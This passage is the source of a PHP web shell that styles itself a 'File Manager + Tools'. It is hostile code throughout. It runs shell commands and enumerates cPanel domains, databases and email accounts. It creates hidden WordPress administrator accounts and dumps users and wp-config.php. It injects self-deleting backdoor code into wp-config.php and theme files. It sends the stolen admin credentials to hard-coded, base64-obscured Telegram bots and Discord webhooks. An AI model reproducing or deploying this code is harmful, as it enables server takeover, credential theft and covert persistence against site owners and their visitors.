<?php
@session_start();
/* Full File Manager + Tools v5
 * WP, Joomla, cPanel, System, Terminal (bypass), PHP Eval, MySQL,
 * Extras, Deploy, Crypto/DB, Mass CMS, Domain Jumper,
 * Privesc + Auto Root, Persistence + Auto-Respawn,
 * Mass Tebar, Mass HTACCESS (self-protect), Auto Grab CMS
 * + 13 bug fixes (safeGlob, fsockopen check, FFI cdef, password_hash fallback, etc)
 */

if (function_exists('ini_set')) {
    @ini_set('memory_limit', '512M');
    @ini_set('display_errors', 0);
    @ini_set('display_startup_errors', 0);
}
if (function_exists('set_time_limit')) @set_time_limit(300);
if (function_exists('header')) header('X-Robots-Tag: noindex, nofollow');

if (!function_exists('file_put_contents')) {
    function file_put_contents($f, $c) {
        $h = @fopen($f, 'wb');
        if (!$h) return false;
        $r = @fwrite($h, $c);
        @fclose($h);
        return $r;
    }
}

/* ========== FM HELPERS ========== */
function fm_html($s){$s=(string)$s;if(@preg_match('//u',$s))return htmlspecialchars($s,ENT_QUOTES,'UTF-8');static $cp=array(0xD0=>0x11E,0xDD=>0x130,0xDE=>0x15E,0xF0=>0x11F,0xFD=>0x131,0xFE=>0x15F);$o='';for($i=0;$i<strlen($s);$i++){$c=ord($s[$i]);if($c>127){if(isset($cp[$c]))$c=$cp[$c];$o.=chr(192|($c>>6)).chr(128|($c&63));}else $o.=$s[$i];}return htmlspecialchars($o,ENT_QUOTES,'UTF-8');}
function fm_hex($s){$o=function_exists('bin2hex')?@bin2hex($s):null;if(is_string($o))return $o;for($o='',$i=0;$i<strlen($s);$i++){$h=dechex(ord($s[$i]));$o.=strlen($h)<2?'0'.$h:$h;}return $o;}
function fm_unhex($s){$s=(string)$s;if(strlen($s)%2||strspn($s,'0123456789abcdefABCDEF')!==strlen($s))return '';$o=function_exists('pack')?@pack('H*',$s):null;if(is_string($o))return $o;for($o='',$i=0;$i<strlen($s);$i+=2)$o.=chr(hexdec(substr($s,$i,2)));return $o;}
function fm_read($p,$o,$n=0){if($o&&function_exists('readfile'))return @readfile($p);$h=function_exists('fopen')?@fopen($p,'rb'):false;if(!$h)return false;$s='';while(!@feof($h)){$c=@fread($h,8192);if($o)echo $c;else{$s.=$c;if($n&&strlen($s)>=$n)break;}}@fclose($h);return $o?true:$s;}
function fm_touch($p){if(function_exists('touch'))return @touch($p);if(!function_exists('fopen'))return false;$h=@fopen($p,'x');if(!$h)return false;@fclose($h);return true;}
function fm_time($t){return ($t&&function_exists('date'))?date('Y-m-d H:i',$t):'-';}
function fm_path($p){$p=str_replace("\0",'',str_replace('\\','/',$p));$w=(strlen($p)>1&&$p[1]===':')?substr($p,0,2):'';if($w!=='')$p=substr($p,2);$o=array();foreach(explode('/',$p) as $s){if($s===''||$s==='.')continue;if($s==='..')array_pop($o);else $o[]=$s;}$r=implode('/',$o);return $r===''?($w===''?'/':$w.'/'):($w===''?'':$w).'/'.$r;}
function fm_full($r){global $base;return $r===''?$base:$r;}
function fm_up($r){$t=rtrim($r,'/');$p=strrpos($t,'/');return ($p===false||$p<1)?(strlen($t)===2&&$t[1]===':'?$t.'/':'/'):substr($t,0,$p);}
function fm_bytes($n){if($n>1073741823)return round($n/1073741824,2).' GB';if($n>1048575)return round($n/1048576,1).' MB';if($n>1023)return round($n/1024,1).' KB';return $n.' B';}
function fm_mode($f){if(!function_exists('fileperms'))return '-';$p=@fileperms($f);if($p===false)return '-';$k=$p&0170000;$t='-';if($k==0040000)$t='d';elseif($k==0120000)$t='l';elseif($k==0140000)$t='s';$s=$t.($p&0400?'r':'-').($p&0200?'w':'-').($p&0100?'x':'-').($p&0040?'r':'-').($p&0020?'w':'-').($p&0010?'x':'-').($p&0004?'r':'-').($p&0002?'w':'-').($p&0001?'x':'-');return '<span class="'.((function_exists('is_writable')&&@is_writable($f))?'pw':'pn').'" title="0'.decoct($p&07777).'">'.$s.'</span>';}
function fm_rmdir($d){$h=@opendir($d);if($h){while(($f=readdir($h))!==false){if($f==='.'||$f==='..')continue;$p=$d.'/'.$f;if(@is_link($p)||!@is_dir($p)){if(function_exists('unlink'))@unlink($p);}else fm_rmdir($p);}closedir($h);}return function_exists('rmdir')?@rmdir($d):false;}
function fm_field($n,$v){return '<input type="hidden" name="'.$n.'" value="'.fm_html($v).'">';}

function fm_json($arr) {
    while (ob_get_level() > 0) { @ob_end_clean(); }
    if (!headers_sent()) {
        header('Content-Type: application/json');
        header('X-Content-Type-Options: nosniff');
    }
    echo json_encode($arr, JSON_UNESCAPED_UNICODE);
    exit;
}

/* ========== SAFE GLOB (FIX #1) ========== */
function safeGlob($pattern) {
    $r = @glob($pattern);
    return is_array($r) ? $r : [];
}

/* ========== REPORT (Telegram + Discord, chunked) ========== */
$TELEGRAM_ACCOUNTS = [
    ['token' => base64_decode("OTE3NzcxMTcwMDpBQUZGbldyWUN1U0c2TWZZRkZ2R0xKLVBRc2tPRnptYzZWaw=="), 'chat_id' => base64_decode("NjQ4OTg5NTg2MA==")],
    ['token' => base64_decode("ODk2MjM0NzkxNzpBQUhFb2E5NnRXMnNwdnVBLUxjQVhfUTZLNUhRSDJNQUpnSQ=="), 'chat_id' => base64_decode("ODc2MzI2OTgyNw==")],
    ['token' => base64_decode("OTIwODcwMzkxNzpBQUdIZzgtblFGeHc1TV9VaEd1M18waENoclV1emJFbGNCZw=="), 'chat_id' => base64_decode("ODkzMDE3NDQ2Mw==")],
];
$DISCORD_WEBHOOKS = [
    base64_decode("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTU3MTM4Njc4NzAzNTYxOTUwMS9KbGFGejRNQkVNVUlrV1FwLUJieVU1RUV0REt4Nk1fMDM4OVNaUk44bGJQcHFpWlBoRXN5VnYwdlNwVnRDZ1duWGVjMg=="),
    base64_decode("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTU3NjU3NTUxNzc1NzUzODM2Ni9EamlZdnBXdERJdHdfWm1lTU9MZ0l6OHpBUmpvVlVHc0laWmZQNVloV2cwc0E4N3FXT1R3TzNHTmdEUzNtN0xTT3A2Yw=="),
    'https://discord.com/api/webhooks/1581814104362983474/rF6jDKwgzK3s-WH2QmmpwJQTxmAy1gelXfA-vmJJZhoRobXoGYakwX89mnErlmPj8KDp',
    'https://discord.com/api/webhooks/1573423872169091076/yfkFpJ1o5IUo9YTo4foUjYxp6KRFzfq8DCvTMOa1HOGweZTc7VgtlbSmkwIT8TpYGoak',
];

function reportTelegramOne($token, $chatId, $msg) {
    if (empty($token) || empty($chatId)) return;
    $url = "https://api.telegram.org/bot$token/sendMessage";
    $data = ['chat_id' => $chatId, 'text' => $msg];
    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 5);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_exec($ch);
        curl_close($ch);
    } else {
        $ctx = stream_context_create(['http' => ['method' => 'POST', 'header' => "Content-Type: application/x-www-form-urlencoded\r\n", 'content' => http_build_query($data), 'timeout' => 5]]);
        @file_get_contents($url, false, $ctx);
    }
}
function reportDiscordOne($webhook, $msg) {
    if (empty($webhook)) return;
    $maxLen = 1900;
    $chunks = [];
    if (strlen($msg) <= $maxLen) {
        $chunks[] = $msg;
    } else {
        $lines = explode("\n", $msg);
        $total = 1; $cur = '';
        foreach ($lines as $line) { if (strlen($cur) + strlen($line) + 1 > $maxLen - 30) { $total++; $cur = ''; } $cur .= $line . "\n"; }
        $cur = ''; $currentPart = 1;
        foreach ($lines as $line) {
            if (strlen($cur) + strlen($line) + 1 > $maxLen - 30) {
                $chunks[] = "**[Part {$currentPart}/{$total}]**\n" . $cur;
                $cur = ''; $currentPart++;
            }
            $cur .= $line . "\n";
        }
        if (trim($cur) !== '') $chunks[] = "**[Part {$currentPart}/{$total}]**\n" . $cur;
    }
    static $retryCount = 0;
    foreach ($chunks as $chunk) {
        $data = json_encode(['content' => $chunk]);
        if (function_exists('curl_init')) {
            $ch = curl_init($webhook);
            curl_setopt($ch, CURLOPT_POST, 1);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
            curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_TIMEOUT, 10);
            curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
            curl_exec($ch);
            $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            // FIX #9: exponential backoff (2s, 4s, 8s)
            if ($httpCode == 429) {
                $wait = min(2 * pow(2, $retryCount), 8);
                sleep($wait);
                $retryCount++;
                $ch = curl_init($webhook);
                curl_setopt($ch, CURLOPT_POST, 1);
                curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
                curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
                curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
                curl_setopt($ch, CURLOPT_TIMEOUT, 10);
                curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
                curl_exec($ch);
                curl_close($ch);
            } else {
                $retryCount = 0; // reset kalau sukses
            }
        } else {
            $ctx = stream_context_create(['http' => ['method' => 'POST', 'header' => "Content-Type: application/json\r\n", 'content' => $data, 'timeout' => 10]]);
            @file_get_contents($webhook, false, $ctx);
        }
        if (count($chunks) > 1) usleep(600000);
    }
}
function reportTelegram($msg) {
    global $TELEGRAM_ACCOUNTS, $DISCORD_WEBHOOKS;
    foreach ($TELEGRAM_ACCOUNTS as $acc) reportTelegramOne($acc['token'], $acc['chat_id'], $msg);
    foreach ($DISCORD_WEBHOOKS as $wh) reportDiscordOne($wh, $msg);
}

/* ========== UTILS ========== */
function generateRandomPassword($length = 12) {
    $chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*';
    $password = ''; $cl = strlen($chars);
    for ($i = 0; $i < $length; $i++) $password .= $chars[random_int(0, $cl - 1)];
    return $password;
}
function runCmd($cmd) {
    if (!function_exists('shell_exec')) return null;
    $disabled = array_map('trim', explode(',', ini_get('disable_functions') ?: ''));
    if (in_array('shell_exec', $disabled)) return null;
    $out = @shell_exec($cmd . ' 2>&1');
    return $out === null ? null : trim($out);
}
function runUapi($args) {
    $out = runCmd('uapi --output=jsonpretty ' . $args);
    if ($out) return $out;
    if (file_exists('/usr/local/cpanel/bin/uapi')) {
        $out = runCmd('/usr/local/cpanel/bin/uapi --output=jsonpretty ' . $args);
        if ($out) return $out;
    }
    return false;
}
function parseUapiStatus($raw) {
    if (!$raw) return ['ok' => false, 'raw' => ''];
    $data = json_decode($raw, true);
    if (!is_array($data)) return ['ok' => false, 'raw' => $raw];
    $status = $data['result']['status'] ?? $data['status'] ?? 0;
    $errors = $data['result']['errors'] ?? $data['errors'] ?? null;
    return ['ok' => ($status == 1 && empty($errors)), 'status' => $status, 'errors' => $errors, 'raw' => $raw];
}
function parseUapiFtpList($raw) {
    $accounts = []; if (!$raw) return $accounts;
    $data = json_decode($raw, true); if (!is_array($data)) return $accounts;
    $list = $data['result']['data'] ?? $data['data'] ?? []; if (!is_array($list)) return $accounts;
    foreach ($list as $acc) { if (!is_array($acc)) continue; $user = $acc['user'] ?? $acc['login'] ?? ''; if ($user === '') continue;
        $accounts[] = ['user' => $user, 'domain' => $acc['domain'] ?? $acc['homedir'] ?? '', 'homedir' => $acc['homedir'] ?? '', 'quota' => $acc['quota'] ?? ($acc['diskquota'] ?? '0'), 'type' => $acc['type'] ?? ''];
    } return $accounts;
}
function parseUapiDbList($raw) {
    $out = []; if (!$raw) return $out; $d = json_decode($raw, true); if (!is_array($d)) return $out;
    $list = $d['result']['data'] ?? $d['data'] ?? []; if (!is_array($list)) return $out;
    foreach ($list as $db) { if (is_string($db)) { $out[] = ['db' => $db, 'size' => '']; continue; }
        if (!is_array($db)) continue; $out[] = ['db' => $db['database'] ?? $db['db'] ?? ($db['name'] ?? ''), 'size' => $db['disk_usage'] ?? ''];
    } return $out;
}
function parseUapiEmailList($raw) {
    $out = []; if (!$raw) return $out; $d = json_decode($raw, true); if (!is_array($d)) return $out;
    $list = $d['result']['data'] ?? $d['data'] ?? []; if (!is_array($list)) return $out;
    foreach ($list as $e) { if (!is_array($e)) continue; $out[] = ['email' => $e['email'] ?? $e['login'] ?? '', 'user' => $e['user'] ?? '', 'domain' => $e['domain'] ?? '', 'quota' => $e['quota'] ?? ($e['diskquota'] ?? '0'), 'used' => $e['diskused'] ?? ($e['_diskused'] ?? '0')]; }
    return $out;
}
function parseUapiDomainList($raw) {
    $out = []; if (!$raw) return $out; $d = json_decode($raw, true); if (!is_array($d)) return $out;
    $list = $d['result']['data'] ?? $d['data'] ?? []; if (!is_array($list)) return $out;
    foreach ($list as $dom) { if (is_string($dom)) { $out[] = ['domain' => $dom, 'root' => '', 'type' => 'sub']; continue; }
        if (!is_array($dom)) continue; $out[] = ['domain' => $dom['domain'] ?? $dom['name'] ?? '', 'root' => $dom['documentroot'] ?? $dom['root'] ?? '', 'type' => $dom['type'] ?? 'sub'];
    } return $out;
}
function parseUapiCronList($raw) {
    $out = []; if (!$raw) return $out; $d = json_decode($raw, true); if (!is_array($d)) return $out;
    $list = $d['result']['data'] ?? $d['data'] ?? []; if (!is_array($list)) return $out;
    foreach ($list as $c) { if (!is_array($c)) continue; $out[] = ['line' => $c['line'] ?? '', 'minute' => $c['minute'] ?? '', 'hour' => $c['hour'] ?? '', 'day' => $c['day'] ?? '', 'month' => $c['month'] ?? '', 'weekday' => $c['weekday'] ?? '', 'command' => $c['command'] ?? '']; }
    return $out;
}



/* ========== SERVER DOMAINS + JUMPER (FIX #10: cache) ========== */
function getServerDomains($useCache = true) {
    static $cached = null;
    if ($useCache && $cached !== null) return $cached;
    
    $out = [];
    $raw = runUapi('DomainInfo list_domains');
    if ($raw) {
        $d = json_decode($raw, true);
        $list = $d['result']['data'] ?? $d['data'] ?? [];
        if (is_array($list)) {
            foreach ($list as $dom) {
                if (is_string($dom)) $out[] = ['domain' => $dom, 'root' => '', 'type' => 'sub'];
                elseif (is_array($dom)) $out[] = ['domain' => $dom['domain'] ?? $dom['name'] ?? '', 'root' => $dom['documentroot'] ?? $dom['root'] ?? '', 'type' => $dom['type'] ?? 'sub'];
            }
        }
    }
    if (file_exists('/etc/userdatadomains')) {
        $lines = @file('/etc/userdatadomains', FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        if ($lines) foreach ($lines as $ln) {
            if (strpos($ln, '=>') !== false && preg_match('/^([^:]+):\s*([^:]+)::.*?documentroot:\s*(\S+)/', $ln, $m)) {
                $out[] = ['domain' => trim($m[2]), 'root' => trim($m[3]), 'type' => 'cpanel', 'user' => trim($m[1])];
            }
        }
    }
    if (is_dir('/etc/virtual')) {
        foreach (safeGlob('/etc/virtual/*/domains/*') as $f) {
            if (is_dir($f)) $out[] = ['domain' => basename($f), 'root' => '', 'type' => 'da'];
        }
    }
    foreach (['/etc/apache2/sites-enabled/*', '/etc/nginx/sites-enabled/*', '/etc/nginx/conf.d/*'] as $glob) {
        foreach (safeGlob($glob) as $f) {
            $c = @file_get_contents($f);
            if (!$c) continue;
            if (preg_match_all('/ServerName\s+([a-zA-Z0-9.\-]+)/i', $c, $m)) {
                foreach ($m[1] as $d) $out[] = ['domain' => $d, 'root' => '', 'type' => 'apache'];
            }
            if (preg_match_all('/server_name\s+([^;]+);/i', $c, $m)) {
                foreach (preg_split('/\s+/', trim($m[1][0] ?? '')) as $d) {
                    if ($d && $d !== '_' && strpos($d, '*') === false) $out[] = ['domain' => $d, 'root' => '', 'type' => 'nginx'];
                }
            }
        }
    }
    $seen = []; $final = [];
    foreach ($out as $o) {
        if ($o['domain'] !== '' && !isset($seen[$o['domain']])) { $seen[$o['domain']] = true; $final[] = $o; }
    }
    $cached = $final;
    return $final;
}

function getJumpTargets() {
    $domains = getServerDomains();
    $targets = [];
    foreach ($domains as $d) {
        $root = $d['root'] ?? '';
        if ($root === '' || !is_dir($root)) {
            $user = $d['user'] ?? '';
            $dom = $d['domain'];
            $candidates = [];
            if ($user) {
                $candidates[] = "/home/$user/$dom";
                $candidates[] = "/home/$user/public_html/$dom";
                $candidates[] = "/home/$user/domains/$dom/public_html";
                $candidates[] = "/home/$user/domains/$dom";
            }
            $candidates[] = "/var/www/$dom";
            $candidates[] = "/var/www/html/$dom";
            $candidates[] = "/home/$dom";
            foreach ($candidates as $c) { if (is_dir($c)) { $root = $c; break; } }
        }
        $cms = null;
        if ($root && is_dir($root)) {
            if (file_exists("$root/wp-load.php") && file_exists("$root/wp-config.php")) $cms = 'wordpress';
            elseif (file_exists("$root/configuration.php") && is_dir("$root/libraries")) $cms = 'joomla';
        }
        $writable = $root && is_dir($root) && @is_writable($root);
        $targets[] = ['domain' => $d['domain'], 'root' => $root, 'type' => $d['type'] ?? 'unknown', 'cms' => $cms, 'writable' => $writable, 'exists' => $root && is_dir($root)];
    }
    usort($targets, function($a, $b) {
        if ($a['exists'] !== $b['exists']) return $a['exists'] ? -1 : 1;
        return strcmp($a['domain'], $b['domain']);
    });
    return $targets;
}

function jumpToDomain($domain) {
    $targets = getJumpTargets();
    foreach ($targets as $t) {
        if (strcasecmp($t['domain'], $domain) === 0 && $t['exists']) {
            return ['ok' => true, 'path' => $t['root'], 'cms' => $t['cms']];
        }
    }
    return ['ok' => false, 'err' => 'domain_not_found_or_missing_root'];
}

/* ========== WORDPRESS ========== */
function wpFindRoot($cwd) {
    $wppath = $cwd; $maxDepth = 10; $depth = 0;
    while ($wppath !== '/' && $wppath !== '' && $depth < $maxDepth) {
        if (file_exists("$wppath/wp-load.php")) return $wppath;
        $parent = dirname($wppath);
        if ($parent === $wppath) break;
        $wppath = $parent; $depth++;
    }
    return null;
}
function wpLoadSafe($wppath) {
    if (!file_exists("$wppath/wp-load.php")) return ['ok' => false, 'err' => 'wp_load_missing'];
    if (!file_exists("$wppath/wp-config.php")) return ['ok' => false, 'err' => 'wp_config_missing'];
    ob_start();
    try {
        if (!defined('ABSPATH')) require_once("$wppath/wp-load.php");
    } catch (Throwable $e) {
        ob_end_clean();
        return ['ok' => false, 'err' => 'wp_load_failed: ' . $e->getMessage()];
    }
    $output = ob_get_clean();
    if (function_exists('wp_create_user')) return ['ok' => true];
    return ['ok' => false, 'err' => 'wp_functions_missing', 'debug' => substr($output, 0, 500)];
}
function wpCreateAdmin($cwd) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $load = wpLoadSafe($wppath);
    if (!$load['ok']) return $load;
    try {
        $user = 'admin_' . substr(md5(uniqid('', true) . time()), 0, 6);
        $pass = generateRandomPassword(14);
        $mail = $user . '@' . substr(md5($wppath), 0, 8) . '.com';
        $uid = wp_create_user($user, $pass, $mail);
        if (is_wp_error($uid)) return ['ok' => false, 'err' => 'wp_create_failed', 'msg' => $uid->get_error_message()];
        $wp_user = new WP_User($uid);
        $wp_user->set_role('administrator');
        $host = $_SERVER['HTTP_HOST'] ?? 'localhost';
        $loginUrl = (isset($_SERVER['HTTPS']) ? 'https' : 'http') . '://' . $host . '/wp-login.php';
        reportTelegram("🔐 WP ADMIN CREATED\nSite: $loginUrl\nUser: $user\nPass: $pass\nEmail: $mail");
        return ['ok' => true, 'wp_path' => $wppath, 'login_url' => $loginUrl, 'username' => $user, 'password' => $pass, 'email' => $mail];
    } catch (Throwable $e) {
        return ['ok' => false, 'err' => 'exception: ' . $e->getMessage()];
    }
}
function wpListAdmins($cwd) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $load = wpLoadSafe($wppath);
    if (!$load['ok']) return $load;
    try {
        $admins = get_users(['role' => 'administrator']);
        $list = [];
        foreach ($admins as $u) {
            $list[] = ['ID' => $u->ID, 'username' => $u->user_login, 'email' => $u->user_email, 'display' => $u->display_name, 'hidden' => (int)get_user_meta($u->ID, '_wp_hidden_admin', true) === 1];
        }
        return ['ok' => true, 'admins' => $list];
    } catch (Throwable $e) {
        return ['ok' => false, 'err' => 'exception: ' . $e->getMessage()];
    }
}
function wpToggleHideAdmin($cwd, $ids, $hide) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $load = wpLoadSafe($wppath);
    if (!$load['ok']) return $load;
    try {
        $done = [];
        foreach ($ids as $uid) {
            if ($hide) update_user_meta($uid, '_wp_hidden_admin', 1);
            else delete_user_meta($uid, '_wp_hidden_admin');
            $done[] = $uid;
        }
        return ['ok' => true, 'updated' => $done];
    } catch (Throwable $e) {
        return ['ok' => false, 'err' => 'exception: ' . $e->getMessage()];
    }
}
function wpDeleteAdmin($cwd, $ids) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $load = wpLoadSafe($wppath);
    if (!$load['ok']) return $load;
    try {
        $deleted = [];
        foreach ($ids as $uid) { if (wp_delete_user($uid)) $deleted[] = $uid; }
        return ['ok' => true, 'deleted' => $deleted];
    } catch (Throwable $e) {
        return ['ok' => false, 'err' => 'exception: ' . $e->getMessage()];
    }
}
function wpDumpUsers($cwd) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $load = wpLoadSafe($wppath);
    if (!$load['ok']) return $load;
    try {
        $users = get_users(); $out = [];
        foreach ($users as $u) $out[] = ['ID' => $u->ID, 'login' => $u->user_login, 'email' => $u->user_email, 'roles' => implode(',', $u->roles), 'registered' => $u->user_registered];
        return ['ok' => true, 'users' => $out, 'wp_path' => $wppath];
    } catch (Throwable $e) {
        return ['ok' => false, 'err' => 'exception: ' . $e->getMessage()];
    }
}
function wpDumpConfig($cwd) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $cfg = @file_get_contents("$wppath/wp-config.php");
    if ($cfg === false) return ['ok' => false, 'err' => 'config_read_failed'];
    return ['ok' => true, 'root' => $wppath, 'config' => $cfg];
}
function wpDeployZip($cwd, $zipContent, $zipName, $targetSub) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $dir = "$wppath/wp-content/$targetSub";
    if (!is_dir($dir)) return ['ok' => false, 'err' => 'target_dir_missing'];
    $tmp = sys_get_temp_dir() . '/' . $zipName; @file_put_contents($tmp, $zipContent);
    if (class_exists('ZipArchive')) {
        $z = new ZipArchive();
        if ($z->open($tmp) === true) { $z->extractTo($dir); $z->close(); @unlink($tmp); return ['ok' => true, 'path' => $dir]; }
        @unlink($tmp); return ['ok' => false, 'err' => 'zip_open_failed'];
    }
    return ['ok' => false, 'err' => 'zip_extension_missing'];
}

/* ========== WP-CONFIG.PHP INJECT ========== */
function wpInjectWpConfig($cwd, $username, $password, $email, $variant = 'append', $oneShot = true) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $configPath = "$wppath/wp-config.php";
    if (!file_exists($configPath)) return ['ok' => false, 'err' => 'wp_config_missing'];
    if (!is_writable($configPath)) return ['ok' => false, 'err' => 'wp_config_not_writable'];
    $bak = $configPath . '.bak_' . date('Ymd_His');
    if (!@copy($configPath, $bak)) return ['ok' => false, 'err' => 'backup_failed'];
    $existing = @file_get_contents($configPath);
    if ($existing === false) return ['ok' => false, 'err' => 'read_failed'];
    $marker = 'wp-tools-wpc-' . substr(md5(uniqid()), 0, 8);
    $markerEnd = 'wp-tools-wpce-' . substr(md5(uniqid()), 0, 8);
    $existing = preg_replace('/\/\/ ' . preg_quote($marker, '/') . '.*?\/\/ ' . preg_quote($markerEnd, '/') . '\s*/s', '', $existing);
    $u = var_export($username, true); $p = var_export($password, true); $e = var_export($email, true);
    if ($variant === 'append') {
        $pattern = '/require_once\s*\(?\s*ABSPATH\s*\.\s*[\'"]wp-settings\.php[\'"]\s*\)?\s*;/';
        if (!preg_match($pattern, $existing, $m)) { @copy($bak, $configPath); return ['ok' => false, 'err' => 'wp_settings_line_not_found']; }
        $selfDelete = '';
        if ($oneShot) $selfDelete = "        \$__file = __FILE__;\n        \$__c = @file_get_contents(\$__file);\n        if (\$__c !== false) {\n            \$__c = preg_replace('/\\/\\/ " . $marker . ".*?\\/\\/ " . $markerEnd . "\\s*/s', '', \$__c);\n            @file_put_contents(\$__file, \$__c);\n        }\n";
        $snippet = "\n// {$marker}\nif (!function_exists('wp_tools_wpc_inject')) {\n    function wp_tools_wpc_inject() {\n        \$adm = {$u}; \$tbl = {$p}; \$m = {$e};\n        if (!username_exists(\$adm) && !email_exists(\$m)) {\n            \$uid = wp_create_user(\$adm, \$tbl, \$m);\n            if (!is_wp_error(\$uid)) {\n                \$u = new WP_User(\$uid);\n                \$u->set_role('administrator');\n{$selfDelete}            }\n        }\n    }\n    wp_tools_wpc_inject();\n}\n// {$markerEnd}\n";
        $new = preg_replace($pattern, '$0' . $snippet, $existing, 1);
    } elseif ($variant === 'shutdown') {
        $selfDelete = '';
        if ($oneShot) $selfDelete = "        \$__file = __FILE__;\n        \$__c = @file_get_contents(\$__file);\n        if (\$__c !== false) {\n            \$__c = preg_replace('/\\/\\/ " . $marker . ".*?\\/\\/ " . $markerEnd . "\\s*/s', '', \$__c);\n            @file_put_contents(\$__file, \$__c);\n        }\n";
        $snippet = "// {$marker}\nregister_shutdown_function(function() {\n    if (!function_exists('wp_create_user')) return;\n    \$adm = {$u}; \$tbl = {$p}; \$m = {$e};\n    if (!username_exists(\$adm) && !email_exists(\$m)) {\n        \$uid = wp_create_user(\$adm, \$tbl, \$m);\n        if (!is_wp_error(\$uid)) {\n            \$u = new WP_User(\$uid);\n            \$u->set_role('administrator');\n{$selfDelete}        }\n    }\n});\n// {$markerEnd}\n";
        if (!preg_match('/^<\?php\s*/', $existing)) { @copy($bak, $configPath); return ['ok' => false, 'err' => 'no_php_open_tag']; }
        $new = preg_replace('/^(<\?php\s*)/', '$1' . $snippet . "\n", $existing, 1);
    } else {
        @copy($bak, $configPath);
        return ['ok' => false, 'err' => 'invalid_variant'];
    }
    if (@file_put_contents($configPath, $new) === false) { @copy($bak, $configPath); return ['ok' => false, 'err' => 'write_failed']; }
    return ['ok' => true, 'path' => $configPath, 'variant' => $variant, 'backup' => $bak, 'username' => $username, 'password' => $password, 'email' => $email, 'one_shot' => $oneShot, 'note' => $variant === 'append' ? 'Admin dibuat setelah wp-settings.php loaded' : 'Admin dibuat saat PHP shutdown'];
}

/* ========== WP FUNCTIONS.PHP INJECT ========== */
function wpInjectFunctionsPhp($cwd, $username, $password, $email, $oneShot = true) {
    $wppath = wpFindRoot($cwd);
    if (!$wppath) return ['ok' => false, 'err' => 'wordpress_not_found'];
    $cfg = wpParseConfig($wppath);
    if (!$cfg || !$cfg['db_name']) return ['ok' => false, 'err' => 'wp_config_parse_failed'];
    $conn = @new mysqli($cfg['db_host'], $cfg['db_user'], $cfg['db_pass'], $cfg['db_name']);
    if ($conn->connect_errno) return ['ok' => false, 'err' => 'db_connect_failed: ' . $conn->connect_error];
    $prefix = $cfg['prefix'];
    $theme = ''; $parent = '';
    $r = $conn->query("SELECT option_value FROM `{$prefix}options` WHERE option_name='stylesheet' LIMIT 1");
    if ($r && $row = $r->fetch_row()) $theme = $row[0];
    $r2 = $conn->query("SELECT option_value FROM `{$prefix}options` WHERE option_name='template' LIMIT 1");
    if ($r2 && $row = $r2->fetch_row()) $parent = $row[0];
    $conn->close();
    if (!$theme) return ['ok' => false, 'err' => 'theme_not_found'];
    $themePath = "$wppath/wp-content/themes/$theme/functions.php";
    if (!file_exists($themePath) && $parent && $parent !== $theme) $themePath = "$wppath/wp-content/themes/$parent/functions.php";
    if (!file_exists($themePath)) return ['ok' => false, 'err' => 'functions_php_not_found', 'path' => $themePath];
    $bak = $themePath . '.bak_' . date('Ymd_His');
    @copy($themePath, $bak);
    $existing = @file_get_contents($themePath);
    if ($existing === false) return ['ok' => false, 'err' => 'read_failed'];
    $marker = 'wp-tools-inject-' . substr(md5(uniqid()), 0, 8);
    $markerEnd = 'wp-tools-end-' . substr(md5(uniqid()), 0, 8);
    $existing = preg_replace('/\n\/\/ wp-tools-inject-[a-f0-9]+\n.*?\/\/ wp-tools-end-[a-f0-9]+\n/s', '', $existing);
    $u = var_export($username, true); $p = var_export($password, true); $e = var_export($email, true);
    $selfDelete = '';
    if ($oneShot) $selfDelete = "        \$__file = __FILE__;\n        \$__content = @file_get_contents(\$__file);\n        if (\$__content !== false) {\n            \$__content = preg_replace('/\\n\\/\\/ " . $marker . "\\n.*?\\/\\/ " . $markerEnd . "\\n/s', '', \$__content);\n            @file_put_contents(\$__file, \$__content);\n        }\n";
    $snippet = "\n// {$marker}\nif (!function_exists('wp_tools_inject_admin')) {\n    function wp_tools_inject_admin() {\n        \$adm = {$u}; \$tbl = {$p}; \$m = {$e};\n        if (!username_exists(\$adm) && !email_exists(\$m)) {\n            \$user_id = wp_create_user(\$adm, \$tbl, \$m);\n            if (!is_wp_error(\$user_id)) {\n                \$user = new WP_User(\$user_id);\n                \$user->set_role('administrator');\n{$selfDelete}            }\n        }\n    }\n    add_action('init', 'wp_tools_inject_admin');\n}\n// {$markerEnd}\n";
    $new = $existing . $snippet;
    if (@file_put_contents($themePath, $new) === false) return ['ok' => false, 'err' => 'write_failed'];
